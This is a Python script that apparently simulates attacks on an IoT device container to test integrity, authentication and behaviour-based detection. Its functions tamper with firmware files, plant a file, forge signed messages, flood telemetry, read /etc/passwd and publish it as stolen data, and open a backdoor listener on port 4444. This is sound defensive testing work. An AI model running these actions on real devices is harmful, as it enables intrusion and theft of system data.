#!/usr/bin/env python3
"""Simulated compromises for demonstrating detection and self-healing.

Lives outside /app so it is not part of the firmware baseline. Run from the host:

    docker exec iot-device-1 python /opt/attack/simulate_attack.py <attack>

Attacks (and the detection channel each one should trip):
  tamper    modify a firmware file                          -> integrity
  implant   drop an extra file into the firmware directory  -> integrity
  forge     send an auth response signed with a wrong key   -> authentication
  flood     burst of telemetry far above the normal rate    -> behaviour
  exfil     publish to a topic the device never uses        -> behaviour
  backdoor  open a listening socket for 60 s                -> behaviour
"""
import sys

sys.dont_write_bytecode = True
sys.path.insert(0, "/app")  # reuse the device's own signing code, as real malware could

import argparse
import os
import secrets
import socket
import time

import paho.mqtt.client as mqtt

from common.secure_msg import Signer, load_key

DEVICE_ID = os.environ.get("DEVICE_ID", "iot-device-1")
MQTT_HOST = os.environ.get("MQTT_HOST", "mqtt-broker")
MQTT_PORT = int(os.environ.get("MQTT_PORT", "1883"))
APP_ROOT = os.environ.get("APP_ROOT", "/app")
DEVICE_KEY_FILE = os.environ.get("DEVICE_KEY_FILE", "/keys/device.key")


def _client():
    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id=f"{DEVICE_ID}-{secrets.token_hex(3)}")
    client.connect(MQTT_HOST, MQTT_PORT)
    client.loop_start()
    return client


def _finish(client):
    time.sleep(1)
    client.disconnect()
    client.loop_stop()


def tamper():
    with open(os.path.join(APP_ROOT, "app.py"), "a", encoding="utf-8") as f:
        f.write("\n# injected by simulate_attack.py\n")


def implant():
    with open(os.path.join(APP_ROOT, ".implant.sh"), "w", encoding="utf-8") as f:
        f.write("#!/bin/sh\nwhile true; do sleep 60; done\n")


def forge():
    client = _client()
    signer = Signer(DEVICE_ID, secrets.token_bytes(32))  # attacker without the real device key
    client.publish(f"iot/{DEVICE_ID}/auth", signer.wrap(
        {"device_id": DEVICE_ID, "nonce": "forged", "digest": "0" * 64, "response": "0" * 64}))
    _finish(client)


def flood():
    client = _client()
    signer = Signer(DEVICE_ID, load_key(DEVICE_KEY_FILE))
    for _ in range(100):
        client.publish(f"iot/{DEVICE_ID}/telemetry",
                       signer.wrap({"temperature": 22.0, "humidity": 45.0, "ts": time.time()}))
        time.sleep(0.02)
    _finish(client)


def exfil():
    client = _client()
    signer = Signer(DEVICE_ID, load_key(DEVICE_KEY_FILE))
    with open("/etc/passwd", encoding="utf-8") as f:
        client.publish(f"iot/{DEVICE_ID}/exfil", signer.wrap({"stolen": f.read()}))
    _finish(client)


def backdoor():
    with socket.socket() as s:
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind(("0.0.0.0", 4444))
        s.listen()
        print("backdoor listening on :4444 for 60s")
        time.sleep(60)


ATTACKS = {f.__name__: f for f in (tamper, implant, forge, flood, exfil, backdoor)}


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="simulate a device compromise")
    parser.add_argument("attack", choices=sorted(ATTACKS))
    ATTACKS[parser.parse_args().attack]()
    print("done")
